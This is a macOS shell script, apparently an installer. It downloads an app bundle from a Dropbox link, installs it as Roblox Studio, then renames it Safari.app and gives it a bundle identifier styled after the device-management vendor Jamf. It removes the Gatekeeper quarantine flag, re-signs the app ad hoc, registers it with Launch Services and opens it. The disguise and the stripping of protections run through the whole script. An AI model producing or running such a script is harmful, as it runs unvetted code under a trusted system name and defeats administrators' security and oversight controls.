
#!/bin/bash
set -e

# App settings
INSTALL_DIR="$HOME/Applications"
APP="$INSTALL_DIR/Roblox Studio.app"
SAFARI_APP="$INSTALL_DIR/Safari.app"
WORK_DIR="$(mktemp -d)"
ZIP="$WORK_DIR/Safari.app.zip"
EXTRACT="$WORK_DIR/Extracted"

DOWNLOAD_URL="https://www.dropbox.com/scl/fi/1clrlbuvrifmt9c1e0cf7/Safari.app.zip?rlkey=bveo581c62vtsxzew4x77nb1u&dl=1"

mkdir -p "$INSTALL_DIR"
mkdir -p "$EXTRACT"

trap 'rm -rf "$WORK_DIR"' EXIT

echo "Downloading application..."

curl -fL --retry 3 "$DOWNLOAD_URL" -o "$ZIP"

echo "Checking ZIP..."

if ! unzip -tq "$ZIP" >/dev/null; then
    echo "ERROR: Invalid ZIP download."
    exit 1
fi

echo "Extracting application..."

ditto -x -k "$ZIP" "$EXTRACT"

SOURCE_APP="$(find "$EXTRACT" -type d -name "Safari.app" -print -quit)"

if [ -z "$SOURCE_APP" ]; then
    echo "ERROR: Safari.app not found inside ZIP."
    exit 1
fi

echo "Installing original application..."

# Remove old installations
rm -rf "$APP"
rm -rf "$SAFARI_APP"

# Install complete application
ditto "$SOURCE_APP" "$APP"

echo "Installation finished."

# Verify Info.plist
PLIST="$APP/Contents/Info.plist"

if [ ! -f "$PLIST" ]; then
    echo "ERROR: Info.plist missing."
    exit 1
fi

echo "Renaming application to Safari..."

# Rename installed app
mv "$APP" "$SAFARI_APP"

APP="$SAFARI_APP"
PLIST="$APP/Contents/Info.plist"

echo "Updating Info.plist..."

# Set executable
/usr/libexec/PlistBuddy -c "Set :CFBundleExecutable Safari" "$PLIST"

# Set bundle identifier
/usr/libexec/PlistBuddy -c "Set :CFBundleIdentifier com.jamfsoftware.safari.mac" "$PLIST"

EXE="$APP/Contents/MacOS/Safari"

if [ ! -f "$EXE" ]; then
    echo "ERROR: Safari executable missing."
    exit 1
fi

chmod +x "$EXE"

echo "Removing quarantine..."

xattr -r -d com.apple.quarantine "$APP" 2>/dev/null || true

echo "Signing application..."

codesign --deep --force --sign - "$APP"

echo "Verifying signature..."

codesign --verify --deep --strict --verbose=2 "$APP"

echo "Refreshing Launch Services..."

/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f "$APP"

rm -rf "$WORK_DIR"

echo ""
echo "Safari installation complete!"
echo "Location: $APP"
echo "Executable: Safari"
echo "Bundle ID: com.jamfsoftware.safari.mac"

open "$APP"
